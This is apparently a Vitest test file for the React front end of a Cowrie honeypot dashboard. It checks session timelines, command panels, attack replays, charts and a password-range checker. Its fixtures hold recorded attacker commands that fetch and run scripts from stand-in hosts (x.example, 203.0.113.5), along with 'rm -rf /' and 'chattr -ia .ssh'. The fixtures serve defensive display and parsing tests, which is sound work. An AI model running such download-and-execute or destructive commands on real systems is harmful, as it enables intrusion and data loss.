import { describe, it, expect, vi, afterEach, beforeEach } from "vitest";
import { render, screen, fireEvent, within, waitFor } from "@testing-library/react";
import ErrorBoundary from "../components/common/ErrorBoundary";
import SessionDrawer from "../components/SessionDrawer";
import CommandsPanel from "../components/CommandsPanel";
import EventsPanel from "../components/EventsPanel";
import FeaturedAttack from "../components/FeaturedAttack";
import PasswordCheck from "../components/PasswordCheck";
import AreaSparkline from "../components/common/AreaSparkline";

const noop = () => {};

const SESSION = {
  session_id: "abc123",
  src_ip: "1.2.3.4",
  country_iso: "CN",
  city: "Beijing",
  org: "Chinanet",
  started_at: "2026-08-16T10:00:00Z",
  duration_ms: 30000,
  events: 6,
  commands: 3,
  logins: 2,
};

describe("ErrorBoundary", () => {
  it("contains a crashing panel and leaves siblings rendered", () => {
    const Boom = () => { throw new Error("kaboom"); };
    vi.spyOn(console, "error").mockImplementation(() => {});
    render(
      <div>
        <ErrorBoundary name="Top commands"><Boom /></ErrorBoundary>
        <p>sibling survived</p>
      </div>
    );
    expect(screen.getByRole("alert")).toHaveTextContent("Top commands failed to render");
    expect(screen.getByText("sibling survived")).toBeInTheDocument();
    vi.restoreAllMocks();
  });

  it("renders children untouched when nothing throws", () => {
    render(<ErrorBoundary name="X"><p>fine</p></ErrorBoundary>);
    expect(screen.getByText("fine")).toBeInTheDocument();
    expect(screen.queryByRole("alert")).toBeNull();
  });
});

describe("SessionDrawer", () => {
  const data = {
    session: { ...SESSION, truncated: false },
    events: [
      { timestamp: "2026-08-16T10:00:00Z", command: null, username: null, password: null, tags: [] },
      { timestamp: "2026-08-16T10:00:05Z", command: null, username: "root", password: "123456", tags: [] },
      { timestamp: "2026-08-16T10:00:20Z", command: "wget http://x/y.sh", username: null, password: null, tags: ["T1105"] },
    ],
  };
  const mitreById = { T1105: { id: "T1105", name: "Ingress Tool Transfer (T1105)", badgeColor: "" } };

  const drawerProps = {
    data, loading: false, error: "", onClose: noop, mitreById,
  };

  it("renders the timeline as connect, login, then command with its technique", () => {
    render(<SessionDrawer {...drawerProps} />);
    const dialog = screen.getByRole("dialog", { name: /session timeline/i });
    expect(within(dialog).getByText("session opened")).toBeInTheDocument();
    expect(within(dialog).getByText("root / 123456")).toBeInTheDocument();
    expect(within(dialog).getByText("wget http://x/y.sh")).toBeInTheDocument();
    expect(within(dialog).getByText(/ingress tool transfer/i)).toBeInTheDocument();
  });

  it("explains each command and opens with what the session did", () => {
    render(
      <SessionDrawer
        {...drawerProps}
        data={{
          ...data,
          events: [
            data.events[1],
            { ...data.events[2], command: "wget http://203.0.113.5/y.sh" },
            { ...data.events[2], command: "sh y.sh" },
          ],
        }}
      />
    );
    expect(screen.getByText("The attacker logged in as root, downloaded y.sh from 203.0.113.5 and tried to run it.")).toBeInTheDocument();
    expect(screen.getByText("Downloads y.sh from 203.0.113.5")).toBeInTheDocument();
    // Only known because an earlier command fetched it.
    expect(screen.getByText("Runs the downloaded file y.sh")).toBeInTheDocument();
  });

  it("moves focus to the close button so keyboard users land inside", () => {
    render(<SessionDrawer {...drawerProps} />);
    expect(screen.getByRole("button", { name: /close session timeline/i })).toHaveFocus();
  });

  it("restores focus to the opener when unmounted", () => {
    const opener = document.createElement("button");
    document.body.appendChild(opener);
    opener.focus();
    const { unmount } = render(<SessionDrawer {...drawerProps} />);
    expect(opener).not.toHaveFocus();
    unmount();
    expect(opener).toHaveFocus();
    opener.remove();
  });

  it("locks background scrolling while open and releases it after", () => {
    const { unmount } = render(<SessionDrawer {...drawerProps} />);
    expect(document.body.style.overflow).toBe("hidden");
    unmount();
    expect(document.body.style.overflow).not.toBe("hidden");
  });

  it("warns when the timeline was truncated", () => {
    render(<SessionDrawer {...drawerProps} data={{ ...data, session: { ...data.session, truncated: true } }} />);
    expect(screen.getByText(/timeline truncated/i)).toBeInTheDocument();
  });
});

describe("CommandsPanel", () => {
  const props = {
    commands: [{ command: "rm -rf /", total: 5, unique_ips: 2, tags: ["T1490"] }],
    commandsError: "", commandsLoading: false, commandsTotal: 1,
    commandFilter: "all", setCommandFilter: noop,
    commandTagCounts: { T1490: 1, T1105: 0 },
    mitreSignatures: [
      { id: "T1490", name: "Impact (T1490)", description: "d", badgeColor: "" },
      { id: "T1105", name: "Ingress (T1105)", description: "d", badgeColor: "" },
    ],
    mitreById: { T1490: { id: "T1490", name: "Impact (T1490)", badgeColor: "" } },
    search: "", onSearch: noop, pageSize: 100,
  };

  it("tags rows from the ids the API returns", () => {
    const { container } = render(<CommandsPanel {...props} />);
    expect(screen.getByText("rm -rf /")).toBeInTheDocument();
    const row = container.querySelector("tbody tr");
    expect(within(row).getByText("Impact")).toBeInTheDocument();
    expect(within(row).getByText("T1490")).toBeInTheDocument();
  });

  it("disables technique chips that match nothing", () => {
    render(<CommandsPanel {...props} />);
    expect(screen.getByRole("button", { name: /Ingress \(T1105\), 0 commands/ })).toBeDisabled();
    expect(screen.getByRole("button", { name: /Impact \(T1490\), 1 command$/ })).toBeEnabled();
  });

  it("separates thousands in the counts", () => {
    render(<CommandsPanel {...props} commands={[{ command: "uname -a", total: 91383, unique_ips: 325, tags: [] }]} />);
    expect(screen.getByText("91,383")).toBeInTheDocument();
  });

  it("explains an empty result differently when a filter is active", () => {
    render(<CommandsPanel {...props} commands={[]} commandFilter="T1105" />);
    expect(screen.getByText(/no commands match the current search or filter/i)).toBeInTheDocument();
  });

  it("survives rows the API sent without a tags array", () => {
    // Guards the class of bug that used to blank the page: an unexpected shape.
    render(<CommandsPanel {...props} commands={[{ command: "ls", total: 1, unique_ips: 1 }]} />);
    expect(screen.getByText("ls")).toBeInTheDocument();
  });
});

describe("AreaSparkline", () => {
  const data = [
    { label: "10:00", value: 5 },
    { label: "11:00", value: 20 },
    { label: "12:00", value: 0 },
  ];

  it("describes itself for screen readers instead of being a bare graphic", () => {
    render(<AreaSparkline data={data} />);
    expect(screen.getByRole("img", { name: /events per hour.*peak 20/i })).toBeInTheDocument();
  });

  it("renders nothing rather than an empty axis when there is no data", () => {
    const { container } = render(<AreaSparkline data={[]} />);
    expect(container.querySelector("svg")).toBeNull();
  });

  it("handles an all-zero series without dividing by zero", () => {
    const { container } = render(<AreaSparkline data={[{ label: "a", value: 0 }, { label: "b", value: 0 }]} />);
    const path = container.querySelector("path[data-series='line']");
    expect(path.getAttribute("d")).not.toMatch(/NaN/);
  });

  it("places a single point without producing NaN coordinates", () => {
    const { container } = render(<AreaSparkline data={[{ label: "only", value: 3 }]} />);
    expect(container.querySelector("path").getAttribute("d")).not.toMatch(/NaN/);
  });

  it("maps one svg unit to one pixel so nothing is distorted", () => {
    // The chart used to stretch a fixed 600x200 viewBox to the container with
    // preserveAspectRatio="none", which scales each axis by a different
    // factor: text came out squashed and the hover dot was an ellipse.
    const { container } = render(<AreaSparkline data={data} height={160} />);
    const svg = container.querySelector("svg");
    expect(svg.getAttribute("preserveAspectRatio")).toBeNull();
    const [, , vbW, vbH] = svg.getAttribute("viewBox").split(" ").map(Number);
    expect(vbW).toBe(Number(svg.getAttribute("width")));
    expect(vbH).toBe(Number(svg.getAttribute("height")));
    expect(vbH).toBe(160);
  });

  it("rounds the y-axis up to readable gridline values", () => {
    // A raw peak produces ticks like 0 / 410 / 819 / 1229 / 1638.
    const { container } = render(<AreaSparkline data={[{ label: "a", value: 1638 }]} />);
    const labels = [...container.querySelectorAll("text")].map((t) => t.textContent);
    for (const tick of ["0", "500", "1,000", "1,500", "2,000"]) {
      expect(labels, `expected a ${tick} gridline`).toContain(tick);
    }
  });

  it("still reports the real peak to screen readers, not the rounded axis", () => {
    render(<AreaSparkline data={[{ label: "a", value: 1638 }]} />);
    expect(screen.getByRole("img", { name: /peak 1638/i })).toBeInTheDocument();
  });
});

describe("FeaturedAttack", () => {
  const attack = {
    session: {
      session_id: "abc123", src_ip: "1.2.3.4", country_iso: "CN",
      city: "Beijing", org: "Chinanet", duration_ms: 20000, events: 3,
    },
    events: [
      { timestamp: "2026-08-16T10:00:00Z", command: null, username: null, password: null, tags: [] },
      { timestamp: "2026-08-16T10:00:05Z", command: null, username: "root", password: "123456", tags: [] },
      { timestamp: "2026-08-16T10:00:20Z", command: "wget http://x/y.sh", username: null, password: null, tags: ["T1105"] },
    ],
  };
  const mitreById = { T1105: { id: "T1105", name: "Ingress Tool Transfer (T1105)" } };
  const props = { data: attack, loading: false, error: "", mitreById };

  /** Reduced motion renders the whole session at once, which is deterministic. */
  const realMatchMedia = window.matchMedia;
  const withReducedMotion = () => {
    window.matchMedia = (query) => ({
      matches: query.includes("prefers-reduced-motion"),
      media: query,
      addEventListener: vi.fn(), removeEventListener: vi.fn(),
      addListener: vi.fn(), removeListener: vi.fn(), dispatchEvent: vi.fn(),
    });
  };
  // Without this the stub leaks into every test that runs afterwards.
  afterEach(() => { window.matchMedia = realMatchMedia; });
  // "Already watched" is persisted, so without clearing it the first test to
  // render would silently suppress the animation in every later one.
  beforeEach(() => window.localStorage.clear());

  it("stands down quietly when there is no session to show", () => {
    // /sessions/featured 404s on a quiet week. That is not an error worth
    // showing a visitor an error box for.
    const { container } = render(<FeaturedAttack {...props} data={null} error="API error 404" />);
    expect(container).toBeEmptyDOMElement();
  });

  it("renders nothing rather than an empty terminal for a session with no events", () => {
    const { container } = render(<FeaturedAttack {...props} data={{ session: attack.session, events: [] }} />);
    expect(container).toBeEmptyDOMElement();
  });

  it("identifies the attacker behind the session", () => {
    render(<FeaturedAttack {...props} />);
    expect(screen.getByText(/1\.2\.3\.4/)).toBeInTheDocument();
    expect(screen.getByText(/Chinanet/)).toBeInTheDocument();
  });

  it("plays the whole session at once when motion is reduced", () => {
    withReducedMotion();
    render(<FeaturedAttack {...props} />);
    // Every line present immediately, no animation to wait on.
    expect(screen.getByText(/connection opened/)).toBeInTheDocument();
    expect(screen.getByText("root / 123456")).toBeInTheDocument();
    expect(screen.getByText("wget http://x/y.sh")).toBeInTheDocument();
    expect(screen.getByText(/session ended/)).toBeInTheDocument();
  });

  it("offers a replay once it has finished", () => {
    withReducedMotion();
    render(<FeaturedAttack {...props} />);
    expect(screen.getByRole("button", { name: /replay/i })).toBeInTheDocument();
  });

  it("lists the techniques the session used", () => {
    withReducedMotion();
    render(<FeaturedAttack {...props} />);
    expect(screen.getByTitle("Ingress Tool Transfer (T1105)")).toBeInTheDocument();
  });

  it("links through to the full timeline", () => {
    withReducedMotion();
    const onOpenFull = vi.fn();
    render(<FeaturedAttack {...props} onOpenFull={onOpenFull} />);
    fireEvent.click(screen.getByRole("button", { name: /full timeline/i }));
    expect(onOpenFull).toHaveBeenCalledWith("abc123");
  });

  it("survives an event the API sent without a tags array", () => {
    withReducedMotion();
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [{ timestamp: "2026-08-16T10:00:00Z", command: "ls", username: null, password: null }],
    }} />);
    expect(screen.getByText("ls")).toBeInTheDocument();
  });

  it("animates on a first visit", () => {
    render(<FeaturedAttack {...props} />);
    // Mid-playback: the closing marker only appears once the replay finishes.
    expect(screen.queryByText(/session ended/)).toBeNull();
    expect(screen.getByRole("button", { name: /pause/i })).toBeInTheDocument();
  });

  it("collapses on a repeat visit", () => {
    // The tallest panel on the page, and the returning viewer has already read
    // it — it should not be in the way of everything below it.
    window.localStorage.setItem("hunajapannu:replayed-session", "abc123");
    render(<FeaturedAttack {...props} />);
    expect(screen.getByRole("button", { name: /show/i })).toBeInTheDocument();
    // Header stays: which attacker this was is the point of the summary.
    expect(screen.getByText(/1\.2\.3\.4/)).toBeInTheDocument();
    // Transcript and technique badges are folded away.
    expect(screen.queryByTitle("Ingress Tool Transfer (T1105)")).toBeNull();
    expect(screen.getByText(/session ended/)).not.toBeVisible();
  });

  it("shows the finished transcript, not the animation, when reopened", () => {
    // The annoyance this exists to fix: watching the same typing animation
    // every single time you open the page.
    window.localStorage.setItem("hunajapannu:replayed-session", "abc123");
    render(<FeaturedAttack {...props} />);
    fireEvent.click(screen.getByRole("button", { name: /show/i }));
    expect(screen.getByText("wget http://x/y.sh")).toBeVisible();
    expect(screen.getByText(/session ended/)).toBeVisible();
    expect(screen.getByRole("button", { name: /replay/i })).toBeInTheDocument();
  });

  it("expands on a first visit", () => {
    render(<FeaturedAttack {...props} />);
    expect(screen.getByRole("button", { name: /hide/i })).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: /show/i })).toBeNull();
  });

  it("stops playback when collapsed, so it is not half over on reopening", () => {
    render(<FeaturedAttack {...props} />);
    fireEvent.click(screen.getByRole("button", { name: /hide/i }));
    fireEvent.click(screen.getByRole("button", { name: /show/i }));
    expect(screen.getByRole("button", { name: /play/i })).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: /pause/i })).toBeNull();
  });

  it("animates again when a genuinely different session is featured", () => {
    window.localStorage.setItem("hunajapannu:replayed-session", "some-older-session");
    render(<FeaturedAttack {...props} />);
    expect(screen.queryByText(/session ended/)).toBeNull();
  });

  it("records the session so the next visit does not replay it", () => {
    render(<FeaturedAttack {...props} />);
    expect(window.localStorage.getItem("hunajapannu:replayed-session")).toBe("abc123");
  });

  it("can be skipped to the end mid-playback", () => {
    render(<FeaturedAttack {...props} />);
    fireEvent.click(screen.getByRole("button", { name: /skip/i }));
    expect(screen.getByText("wget http://x/y.sh")).toBeInTheDocument();
    expect(screen.getByText(/session ended/)).toBeInTheDocument();
    expect(screen.queryByRole("button", { name: /skip/i })).toBeNull();
  });

  it("still renders when localStorage throws (private mode)", () => {
    const spy = vi.spyOn(Storage.prototype, "getItem").mockImplementation(() => {
      throw new Error("denied");
    });
    expect(() => render(<FeaturedAttack {...props} />)).not.toThrow();
    expect(screen.getByText(/1\.2\.3\.4/)).toBeInTheDocument();
    spy.mockRestore();
  });

  it("clamps a giant one-line dropper so the rest of the session stays readable", () => {
    withReducedMotion();
    const blob = `echo ${"A".repeat(2000)} > /tmp/x`;
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [
        { timestamp: "2026-08-16T10:00:20Z", command: blob, username: null, password: null, tags: [] },
        { timestamp: "2026-08-16T10:00:21Z", command: "chmod +x /tmp/x", username: null, password: null, tags: [] },
      ],
    }} />);
    expect(screen.getByText(/\+1,9\d\d characters/)).toBeInTheDocument();
    expect(screen.getByTitle(blob)).toBeInTheDocument();
    expect(screen.getByText("chmod +x /tmp/x")).toBeInTheDocument();
  });

  it("collapses a pasted key file to its header", () => {
    withReducedMotion();
    const key = `-----BEGIN OPENSSH PRIVATE KEY-----\n${"b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAA\n".repeat(20)}-----END OPENSSH PRIVATE KEY-----`;
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [{ timestamp: "2026-08-16T10:00:20Z", command: `echo '${key}' > key.ppk`, username: null, password: null, tags: [] }],
    }} />);
    expect(screen.getByText("echo '-----BEGIN OPENSSH PRIVATE KEY-----…' > key.ppk")).toBeInTheDocument();
  });

  it("replays a one-line script step by step, keeping quoted text whole", () => {
    // Attacks here are usually one long line. Clamped whole, the replay showed
    // the first step and hid the fetch and the run.
    withReducedMotion();
    const line = "uname -a; cd /tmp || cd /var/tmp; echo 'a;b' > k; wget http://x.example/a; chmod +x a; ./a";
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [{ timestamp: "2026-08-16T10:00:20Z", command: line, username: null, password: null, tags: [] }],
    }} />);
    expect(screen.getByText("uname -a")).toBeInTheDocument();
    expect(screen.getByText("cd /tmp || cd /var/tmp")).toBeInTheDocument();
    expect(screen.getByText("echo 'a;b' > k")).toBeInTheDocument();
    expect(screen.getByText("wget http://x.example/a")).toBeInTheDocument();
    expect(screen.getByText("./a")).toBeInTheDocument();
    // Each step is a command of its own.
    expect(screen.getByText(/6 commands in/)).toBeInTheDocument();
  });

  it("says in plain English what each step does, and sums up the session", () => {
    withReducedMotion();
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [
        { timestamp: "2026-08-16T10:00:00Z", command: null, username: "admin", password: "admin", tags: [] },
        { timestamp: "2026-08-16T10:00:05Z", command: null, username: "root", password: "123456", tags: [] },
        { timestamp: "2026-08-16T10:00:20Z", command: "wget http://203.0.113.5/a; curl -O http://203.0.113.5/a; ./a; frobnicate", username: null, password: null, tags: [] },
      ],
    }} />);
    expect(screen.getByText("The attacker logged in as root, downloaded a from 203.0.113.5 and tried to run it.")).toBeInTheDocument();
    expect(screen.getByText("Tries this username and password")).toBeInTheDocument();
    expect(screen.getByText("Gets in with this username and password")).toBeInTheDocument();
    // wget and curl for the same file say it once.
    expect(screen.getAllByText("Downloads a from 203.0.113.5")).toHaveLength(1);
    expect(screen.getByText("Runs the downloaded file a")).toBeInTheDocument();
    // The step nobody is sure about stands alone.
    expect(screen.getByText("frobnicate").closest(".min-w-0").textContent).toBe("  frobnicate");
  });

  it("keeps an explanation hidden, but in place, until its step has been typed", () => {
    // First render of an animated replay: nothing has been typed yet.
    render(<FeaturedAttack {...props} data={{ session: attack.session, events: [attack.events[2]] }} />);
    expect(screen.getByText(/^Downloads y/)).toHaveClass("invisible");
  });

  it("collapses events ingested more than once", () => {
    // A 2026-08-09 session holds twelve exact copies of every event. Replaying
    // "chattr -ia .ssh" twelve times reads as a broken page, not an attack.
    withReducedMotion();
    const dup = { timestamp: "2026-08-16T10:00:20Z", command: "chattr -ia .ssh", username: null, password: null, tags: ["T1098"] };
    render(<FeaturedAttack {...props} data={{ session: attack.session, events: [dup, dup, dup, dup] }} />);
    expect(screen.getAllByText("chattr -ia .ssh")).toHaveLength(1);
  });

  it("keeps a command genuinely run twice at different times", () => {
    // Same text, different instant — that is a real repeat, not a duplicate.
    withReducedMotion();
    render(<FeaturedAttack {...props} data={{
      session: attack.session,
      events: [
        { timestamp: "2026-08-16T10:00:20Z", command: "ls", username: null, password: null, tags: [] },
        { timestamp: "2026-08-16T10:00:25Z", command: "ls", username: null, password: null, tags: [] },
      ],
    }} />);
    expect(screen.getAllByText("ls")).toHaveLength(2);
  });
});

describe("PasswordCheck", () => {
  // sha256("123456") = 8d969eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92
  const HASH = "8d969eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92";
  const props = {
    endpoint: "/api/public/cowrie/passwords/range",
    uniqueCredCount: 203819,
  };

  const typeAndCheck = async (value) => {
    fireEvent.change(screen.getByLabelText(/password to check/i), { target: { value } });
    fireEvent.click(screen.getByRole("button", { name: /^check$/i }));
  };

  // No crypto stub: the test environment has real WebCrypto, so these
  // exercise the actual SHA-256 and the real prefix/suffix split rather than
  // a mock that would happily agree with a broken implementation.
  afterEach(() => { vi.restoreAllMocks(); });

  it("sends only the hash prefix, never the password", async () => {
    // The entire premise of the feature. If this regresses it becomes a
    // credential-harvesting form.
    const fetchMock = vi.fn(() =>
      Promise.resolve({ ok: true, json: () => Promise.resolve({ prefix: "8d9", results: [] }) })
    );
    global.fetch = fetchMock;

    render(<PasswordCheck {...props} />);
    await typeAndCheck("123456");
    await waitFor(() => expect(fetchMock).toHaveBeenCalled());

    const url = String(fetchMock.mock.calls[0][0]);
    // 3 characters, not 5: at this corpus size a 5-char prefix returned
    // exactly one hash, so the anonymity set was the caller alone.
    expect(url).toBe("/api/public/cowrie/passwords/range/8d9");
    expect(url).not.toContain("123456");
    // No body, no second argument carrying one.
    expect(fetchMock.mock.calls[0][1]).toBeUndefined();
  });

  it("reports a match found in the returned range", async () => {
    global.fetch = vi.fn(() =>
      Promise.resolve({
        ok: true,
        json: () => Promise.resolve({
          prefix: "8d9",
          results: [{ suffix: HASH.slice(3), pairs: 3, attempts: 4812, usernames: ["root", "admin"] }],
        }),
      })
    );
    render(<PasswordCheck {...props} />);
    await typeAndCheck("123456");
    expect(await screen.findByText(/seen 4,812 times/i)).toBeInTheDocument();
    expect(screen.getByText("root")).toBeInTheDocument();
  });

  it("says so when the prefix comes back with no matching suffix", async () => {
    // The server answers identically whether or not the password is present;
    // only the local suffix comparison decides.
    global.fetch = vi.fn(() =>
      Promise.resolve({
        ok: true,
        json: () => Promise.resolve({
          prefix: "8d9",
          results: [{ suffix: "a".repeat(61), pairs: 1, attempts: 1, usernames: ["x"] }],
        }),
      })
    );
    render(<PasswordCheck {...props} />);
    await typeAndCheck("123456");
    expect(await screen.findByText(/not in this corpus/i)).toBeInTheDocument();
  });

  it("surfaces a failed lookup instead of implying the password is safe", async () => {
    global.fetch = vi.fn(() => Promise.resolve({ ok: false, status: 500 }));
    render(<PasswordCheck {...props} />);
    await typeAndCheck("123456");
    expect(await screen.findByRole("alert")).toHaveTextContent(/API error 500/);
    expect(screen.queryByText(/not in this corpus/i)).toBeNull();
  });

  it("masks the field by default and can reveal it", () => {
    render(<PasswordCheck {...props} />);
    const input = screen.getByLabelText(/password to check/i);
    expect(input).toHaveAttribute("type", "password");
    fireEvent.click(screen.getByRole("button", { name: /show/i }));
    expect(input).toHaveAttribute("type", "text");
  });

  it("warns against entering a password actually in use", () => {
    render(<PasswordCheck {...props} />);
    expect(screen.getByText(/don't type a password you currently use/i)).toBeInTheDocument();
  });

  it("will not submit an empty value", () => {
    global.fetch = vi.fn();
    render(<PasswordCheck {...props} />);
    expect(screen.getByRole("button", { name: /^check$/i })).toBeDisabled();
    expect(global.fetch).not.toHaveBeenCalled();
  });
});

describe("EventsPanel", () => {
  const events = [{
    timestamp: "2026-08-16T10:00:00Z", src_ip: "1.2.3.4", dest_port: 22,
    username: "root", password: "123456", command: "wget http://x/y.sh",
    session_id: "s1", country_iso: "CN",
  }];
  const props = { events, eventLimit: 50 };

  const EVENTS = [
    { timestamp: "2026-08-16T10:00:00Z", src_ip: "1.1.1.1", dest_port: 22,
      username: null, password: null, command: null, session_id: "a", country_iso: "CN" },
    { timestamp: "2026-08-16T10:00:05Z", src_ip: "2.2.2.2", dest_port: 22,
      username: "root", password: "123456", command: null, session_id: "b", country_iso: "CN" },
    { timestamp: "2026-08-16T10:00:10Z", src_ip: "3.3.3.3", dest_port: 22,
      username: null, password: null, command: "wget http://x/y.sh", session_id: "c", country_iso: "CN" },
  ];

  /** Makes the md breakpoint query match, as it would on a phone. */
  const realMatchMedia = window.matchMedia;
  const asPhone = () => {
    window.matchMedia = (query) => ({
      matches: query.includes("max-width"),
      media: query,
      addEventListener: vi.fn(), removeEventListener: vi.fn(),
      addListener: vi.fn(), removeListener: vi.fn(), dispatchEvent: vi.fn(),
    });
  };
  afterEach(() => { window.matchMedia = realMatchMedia; });

  it("weights rows by what actually happened", () => {
    // Most rows are a bot connecting and trying one password. The few that ran
    // commands used to look identical, which buried the only interesting thing
    // on the page in a hundred rows of noise.
    const { container } = render(<EventsPanel {...props} events={EVENTS} />);
    const rows = [...container.querySelectorAll("tbody tr")];
    expect(rows).toHaveLength(3);
    const [connect, login, command] = rows;
    expect(connect.className).toMatch(/opacity-60/);
    expect(login.className).not.toMatch(/opacity-60/);
    expect(command.className).toMatch(/bg-accent/);
    expect(command.className).not.toMatch(/opacity-60/);
  });

  it("drops the table for cards on a phone", () => {
    // A multi-column nowrap table on a 390px screen is a side-scrolling strip.
    asPhone();
    const { container } = render(<EventsPanel {...props} events={EVENTS} />);
    expect(container.querySelector("table")).toBeNull();
    expect(screen.getByText("wget http://x/y.sh")).toBeInTheDocument();
    expect(screen.getByText("root / 123456")).toBeInTheDocument();
    expect(screen.getByText(/connection only/i)).toBeInTheDocument();
  });

  it("opens the session behind a row, by mouse or keyboard", () => {
    const onOpenSession = vi.fn();
    render(<EventsPanel {...props} events={EVENTS} onOpenSession={onOpenSession} />);
    fireEvent.click(screen.getByTitle("Open session from 3.3.3.3"));
    expect(onOpenSession).toHaveBeenCalledWith("c");
    fireEvent.keyDown(screen.getByTitle("Open session from 2.2.2.2"), { key: "Enter" });
    expect(onOpenSession).toHaveBeenCalledWith("b");
  });

  it("filters the batch by event type", () => {
    const { container } = render(<EventsPanel {...props} events={EVENTS} />);
    fireEvent.click(screen.getByRole("button", { name: "Commands" }));
    expect(container.querySelectorAll("tbody tr")).toHaveLength(1);
    expect(screen.getByText("wget http://x/y.sh")).toBeInTheDocument();
  });

  it("renders an event row", () => {
    render(<EventsPanel {...props} />);
    expect(screen.getByText("1.2.3.4")).toBeInTheDocument();
    expect(screen.getByText("wget http://x/y.sh")).toBeInTheDocument();
  });

  it("shows the waiting message when there is nothing yet", () => {
    render(<EventsPanel {...props} events={[]} />);
    expect(screen.getByText(/waiting for attackers/i)).toBeInTheDocument();
  });

  it("distinguishes a failed load from an empty feed", () => {
    render(<EventsPanel {...props} events={[]} error="API error 502" />);
    expect(screen.getByText(/failed to load events/i)).toBeInTheDocument();
    expect(screen.queryByText(/waiting for attackers/i)).toBeNull();
  });
});

describe("OriginsShare", () => {
  const countries = [
    { country_iso: "NL", total: 600, unique_ips: 1 },
    { country_iso: "US", total: 300, unique_ips: 1 },
  ];

  it("splits all attacks by country and folds the rest into one remainder", async () => {
    const { default: OriginsShare } = await import("../components/OriginsShare");
    render(<OriginsShare countries={countries} lifetimeEvents={1000} />);
    expect(screen.getByText("Netherlands")).toBeInTheDocument();
    expect(screen.getByText("60.0%")).toBeInTheDocument();
    expect(screen.getByText("Everywhere else")).toBeInTheDocument();
    expect(screen.getByText("10.0%")).toBeInTheDocument();
  });

  it("reports a failed request instead of drawing only the remainder", async () => {
    const { default: OriginsShare } = await import("../components/OriginsShare");
    render(<OriginsShare countries={[]} lifetimeEvents={1000} error="API error 500" />);
    expect(screen.getByText(/failed to load countries/i)).toBeInTheDocument();
    expect(screen.queryByText("Everywhere else")).toBeNull();
  });
});

describe("TopMalwarePanel", () => {
  const base = { downloadsError: "", downloadsLoading: false, downloadsTotal: 1, search: "", onSearch: noop, pageSize: 50 };

  it("drops the size column when no sample has a size", async () => {
    const { default: TopMalwarePanel } = await import("../components/TopMalwarePanel");
    const { rerender } = render(<TopMalwarePanel {...base} downloads={[{ sha256: "ab", size_bytes: null }]} />);
    expect(screen.queryByRole("columnheader", { name: "Size" })).toBeNull();
    rerender(<TopMalwarePanel {...base} downloads={[{ sha256: "ab", size_bytes: 2048 }]} />);
    expect(screen.getByRole("columnheader", { name: "Size" })).toBeInTheDocument();
    expect(screen.getByText("2.0 KB")).toBeInTheDocument();
  });
});
